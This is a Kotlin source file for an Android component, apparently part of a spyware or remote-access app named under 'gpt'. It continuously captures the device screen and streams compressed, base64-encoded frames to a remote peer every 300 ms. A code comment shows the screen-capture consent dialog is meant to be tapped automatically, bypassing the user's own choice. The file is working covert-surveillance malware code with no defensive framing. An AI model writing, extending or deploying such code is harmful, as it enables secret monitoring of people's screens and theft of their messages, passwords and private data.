package com.fixo.gpt

import android.content.Context
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Handler
import android.os.Looper
import android.util.Base64
import org.json.JSONObject
import java.io.ByteArrayOutputStream

object ScreenStreamer {
    private var proj: MediaProjection? = null
    private var imageReader: ImageReader? = null
    private var virtualDisplay: android.hardware.display.VirtualDisplay? = null
    private var running = false
    private var net: Net? = null

    fun attach(n: Net) { net = n }

    fun start(ctx: Context) {
        if (running) return
        val data = ScreenData.data ?: return
        val code = ScreenData.resultCode
        val mgr = ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager

        // delay — allow auto-tap on dialog to complete
        Handler(Looper.getMainLooper()).postDelayed({
            try {
                proj = mgr.getMediaProjection(code, data)
            } catch (_: Exception) { return@postDelayed }

            val metrics = ctx.resources.displayMetrics
            val w = metrics.widthPixels
            val h = metrics.heightPixels
            val dpi = metrics.densityDpi

            imageReader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2)
            virtualDisplay = proj?.createVirtualDisplay(
                "scr", w, h, dpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReader?.surface, null, null
            )

            running = true
            val handler = Handler(Looper.getMainLooper())

            val loop = object : Runnable {
                override fun run() {
                    if (!running) return
                    val img = imageReader?.acquireLatestImage()
                    img?.use {
                        try {
                            val bmp = imageToBitmap(it)
                            val baos = ByteArrayOutputStream()
                            bmp.compress(Bitmap.CompressFormat.JPEG, 40, baos)
                            val b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
                            net?.send(JSONObject().put("type", "screen").put("b64", b64))
                        } catch (_: Exception) {}
                    }
                    handler.postDelayed(this, 300)
                }
            }
            handler.post(loop)
        }, 1500)
    }

    fun stop() {
        running = false
        virtualDisplay?.release()
        imageReader?.close()
        proj?.stop()
        virtualDisplay = null
        imageReader = null
        proj = null
    }

    private fun imageToBitmap(img: Image): Bitmap {
        val plane = img.planes[0]
        val bmp = Bitmap.createBitmap(img.width, img.height, Bitmap.Config.ARGB_8888)
        bmp.copyPixelsFromBuffer(plane.buffer)
        return bmp
    }
}